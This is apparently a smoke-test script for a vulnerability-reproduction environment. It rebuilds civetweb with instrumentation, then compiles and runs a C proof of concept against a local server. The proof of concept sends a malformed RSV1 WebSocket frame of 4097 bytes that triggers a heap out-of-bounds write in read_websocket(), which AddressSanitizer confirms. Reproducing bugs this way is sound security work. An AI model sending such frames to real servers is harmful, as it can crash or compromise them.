#!/usr/bin/env bash
set -euo pipefail

script_dir="$(cd "$(dirname "$0")" && pwd)"
example_root="$(cd "$script_dir/.." && pwd)"
slots_file="$example_root/slots/slots.jsonl"

test -f "$slots_file" || {
  echo "missing slots/slots.jsonl; run ./scripts/setup-slots.sh first" >&2
  exit 2
}

slot_json="$(mktemp)"
poc_src="$(mktemp --suffix=.c)"
inst_src="$(mktemp --suffix=.c)"
artifact_root="$(mktemp -d)"
cleanup() {
  rm -f "$slot_json" "$poc_src" "$inst_src"
  rm -rf "$artifact_root"
}
trap cleanup EXIT

head -n 1 "$slots_file" > "$slot_json"
export BRAINAFK_ENV_SLOT_JSON="$slot_json"
export BRAINAFK_ENV_BUNDLE_ROOT="$example_root/environment_bundle"
export BRAINAFK_ENV_GUIDE="$BRAINAFK_ENV_BUNDLE_ROOT/docs/ENVIRONMENT_GUIDE.md"
export BRAINAFK_ARTIFACT_ROOT="$artifact_root"

# 1. Lifecycle preflight: cleanup -> activate -> healthcheck
"$BRAINAFK_ENV_BUNDLE_ROOT/scripts/cleanup-slot.sh" >/dev/null
"$BRAINAFK_ENV_BUNDLE_ROOT/scripts/activate-on-lease.sh" >/dev/null
"$BRAINAFK_ENV_BUNDLE_ROOT/scripts/healthcheck-on-lease.sh"

# 2. Instrument src/civetweb.c in read_websocket() and rebuild libcivetweb.so
sed 's/\/\/ Add trailing 0x00 0x00 0xff 0xff bytes/fprintf(stderr, "INSTRUMENTED read_websocket data_len=%zu\\n", data_len); fflush(stderr);/' \
  "$example_root/src/civetweb.c" > "$inst_src"
"$BRAINAFK_ENV_BUNDLE_ROOT/handbooks/compile-lib/scripts/build-lib.sh" "$inst_src" >/dev/null

# 3. Compile and run a C PoC linking libcivetweb.so that triggers the RSV1 trailer OOB write
cat > "$poc_src" <<'EOF'
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>
#include "civetweb.h"

static int ws_connect(const struct mg_connection *conn, void *cbdata) {
    (void)conn; (void)cbdata; return 0;
}
static int ws_data(struct mg_connection *conn, int bits, char *data, size_t len, void *cbdata) {
    (void)conn; (void)bits; (void)data; (void)len; (void)cbdata; return 1;
}

int main(void) {
    const char *port = getenv("POC_WS_PORT");
    if (!port) port = "18081";
    const char *opts[] = {
        "listening_ports", port,
        "num_threads", "2",
        NULL
    };
    struct mg_callbacks cb;
    memset(&cb, 0, sizeof(cb));
    struct mg_context *ctx = mg_start(&cb, NULL, opts);
    if (!ctx) { fprintf(stderr, "mg_start failed\n"); return 2; }
    mg_set_websocket_handler(ctx, "/ws", ws_connect, NULL, ws_data, NULL, NULL);

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons((uint16_t)atoi(port));
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        perror("connect");
        mg_stop(ctx);
        return 2;
    }

    const char *req =
        "GET /ws HTTP/1.1\r\n"
        "Host: 127.0.0.1\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "Sec-WebSocket-Extensions: permessage-deflate\r\n\r\n";
    if (send(fd, req, strlen(req), 0) < 0) return 2;
    char resp[1024];
    recv(fd, resp, sizeof(resp), 0);

    /* Send masked WebSocket binary frame with FIN=1, RSV1=1 (0xc2), len=4097 */
    uint8_t frame[8 + 4097];
    memset(frame, 0, sizeof(frame));
    frame[0] = 0xc2;
    frame[1] = 0xfe; /* MASK=1, 126 extended 16-bit len */
    frame[2] = (4097 >> 8) & 0xff;
    frame[3] = 4097 & 0xff;
    frame[4] = 0x11; frame[5] = 0x22; frame[6] = 0x33; frame[7] = 0x44;
    if (send(fd, frame, sizeof(frame), 0) < 0) return 2;
    usleep(300000);

    close(fd);
    mg_stop(ctx);
    return 0;
}
EOF

"$BRAINAFK_ENV_BUNDLE_ROOT/handbooks/compile-poc/scripts/build-poc.sh" "$poc_src" poc >/dev/null
"$BRAINAFK_ENV_BUNDLE_ROOT/handbooks/run-poc/scripts/run-poc.sh" >/dev/null
"$BRAINAFK_ENV_BUNDLE_ROOT/handbooks/debug-poc/scripts/collect-evidence.sh" >/dev/null

grep -q "INSTRUMENTED read_websocket data_len=4097" "$artifact_root/run.log"
grep -q "ERROR: AddressSanitizer: heap-buffer-overflow" "$artifact_root/run.log"
grep -q "read_websocket" "$artifact_root/run.log"

# 4. Cleanup restores clean baseline
"$BRAINAFK_ENV_BUNDLE_ROOT/scripts/cleanup-slot.sh" >/dev/null
"$BRAINAFK_ENV_BUNDLE_ROOT/scripts/healthcheck-on-lease.sh" >/dev/null

echo "smoke-test=ok"
